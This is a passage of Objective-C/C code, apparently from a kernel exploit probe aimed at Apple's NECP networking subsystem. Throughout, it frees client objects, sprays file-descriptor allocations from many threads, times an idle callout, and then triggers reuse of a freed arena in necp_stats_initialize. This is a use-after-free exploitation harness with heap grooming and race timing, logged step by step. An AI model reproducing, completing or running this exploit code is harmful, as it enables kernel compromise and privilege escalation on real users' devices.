                    [[ProbeLog shared] log:@"probe25: B%d remove_ballast %d r=%ld e=%d t=%.3f",
                        attempt, c, rr, re, vnl_now() - ta];
                }
            }
            [[ProbeLog shared] log:@"probe25: B%d ballast removed=%d err=%d removed_total=%d t=%.3f",
                attempt, ball_removed, ball_err, removed, vnl_now() - ta];
            for (int i = 0; i < P25_ADDER_WORKERS; i++) {
                if (!p25_uuid_nonzero(wargs[i].cid)) continue;
                long rr = p25_remove_client(fd, wargs[i].cid);
                int re = errno;
                if (rr == 0) removed++;
                [[ProbeLog shared] log:@"probe25: B%d remove_adder %d r=%ld e=%d removed=%d t=%.3f",
                    attempt, i, rr, re, removed, vnl_now() - ta];
            }
            long racc = -1;
            int racce = 0;
            if (p25_uuid_nonzero(acid)) {
                racc = p25_remove_client(fd, acid);
                racce = errno;
                if (racc == 0) removed++;
            }
            [[ProbeLog shared] log:@"probe25: B%d removed anchor client r=%ld e=%d total_removed=%d L=0 (expect stored=2-D); waiting 12s for idle callout fire t=%.3f",
                attempt, racc, racce, removed, vnl_now() - ta];

            static struct p25_spray_arg sargs[P25_SPRAY_THREADS];
            pthread_t sth[P25_SPRAY_THREADS];
            int sstarted = 0;
            atomic_store(&g_p25_spray_stop, 0);
            atomic_store(&g_p25_spray_count, 0);
            for (int i = 0; i < P25_SPRAY_MAX; i++) {
                g_p25_spray_fds[i] = -1;
                g_p25_spray_uaddrs[i] = 0;
            }
            for (int i = 0; i < P25_SPRAY_THREADS; i++) {
                sargs[i].tid = i;
                sargs[i].start_delay = 6.0 + 0.05 * (double)i;
                sargs[i].interval = 0.20;
                if (pthread_create(&sth[i], NULL, p25_spray_thread, &sargs[i]) == 0) sstarted++;
            }
            [[ProbeLog shared] log:@"probe25: B%d spray threads=%d start_delay=6.0s interval=0.20s max=%d t=%.3f",
                attempt, sstarted, P25_SPRAY_MAX, vnl_now() - ta];

            double tw = vnl_now();
            double twl = tw;
            while ((vnl_now() - tw) < 12.0) {
                usleep(200000);
                double tl = vnl_now();
                if (tl - twl >= 4.0 && (tl - tw) < 11.5) {
                    twl = tl;
                    [[ProbeLog shared] log:@"probe25: B%d wait t=%.1f/12.0s (total t=%.3f)", attempt, tl - tw, tl - ta];
                }
            }
            atomic_store(&g_p25_spray_stop, 1);
            for (int i = 0; i < sstarted; i++) pthread_join(sth[i], NULL);
            int spray_alloc = atomic_load(&g_p25_spray_count);
            if (spray_alloc > P25_SPRAY_MAX) spray_alloc = P25_SPRAY_MAX;
            int spray_open = 0;
            for (int i = 0; i < spray_alloc; i++) {
                if (g_p25_spray_fds[i] >= 0) spray_open++;
            }
            [[ProbeLog shared] log:@"probe25: B%d wait done t=%.3f; spray_alloc=%d spray_open=%d; post-callout probes",
                attempt, vnl_now() - ta, spray_alloc, spray_open];

            // 5) V1: fresh client + stats flow.  D=0 (active NULL after callout) creates
            //    a NEW arena; D=1 (active dangling, L=0 free) uses the freed nai inside
            //    necp_stats_initialize.
            uint8_t ncid[16];
            uint8_t nbuf[60];
            memset(ncid, 0, 16);
            memset(nbuf, 0, 60);
            long nc = p25_add_client(fd, ncid);
            int nce = errno;
            long nf = -1;
            int nfe = 0;
            uint64_t nu = 0;
            if (nc == 0) {
                nf = p25_add_flow(fd, ncid, nbuf);
                nfe = errno;
                if (nf == 0) {
                    memcpy(&nu, nbuf + 52, 8);
                }
            }
            [[ProbeLog shared] log:@"probe25: B%d V1 post-callout add_client r=%ld e=%d add_flow r=%ld e=%d uaddr=%llu safe=%d vec=%d t=%.3f",
                attempt, nc, nce, nf, nfe, nu, p25_safe_read(nu), p25_mapping_vec(nu), vnl_now() - ta];

            [[ProbeLog shared] log:@"probe25: B%d V1 done; closing fdA (alias active release on reclaimed arena if D=1) t=%.3f", attempt, vnl_now() - ta];
            close(fd);
            [[ProbeLog shared] log:@"probe25: B%d fdA closed cleanly t=%.3f; closing %d spray fds", attempt, vnl_now() - ta, spray_open];
            int sclosed = 0;
            for (int i = 0; i < spray_alloc; i++) {
                int sfd = g_p25_spray_fds[i];
                if (sfd < 0) continue;
                close(sfd);
                sclosed++;
                if ((sclosed % 16) == 0) {
                    [[ProbeLog shared] log:@"probe25: B%d closed spray fds=%d/%d t=%.3f", attempt, sclosed, spray_open, vnl_now() - ta];
                }
            }
            [[ProbeLog shared] log:@"probe25: B%d closed all spray fds=%d cleanly; next attempt t=%.3f", attempt, sclosed, vnl_now() - ta];
            usleep(150000);
        }
    }

    [[ProbeLog shared] log:@"probe25: all attempts completed without panic"];
}
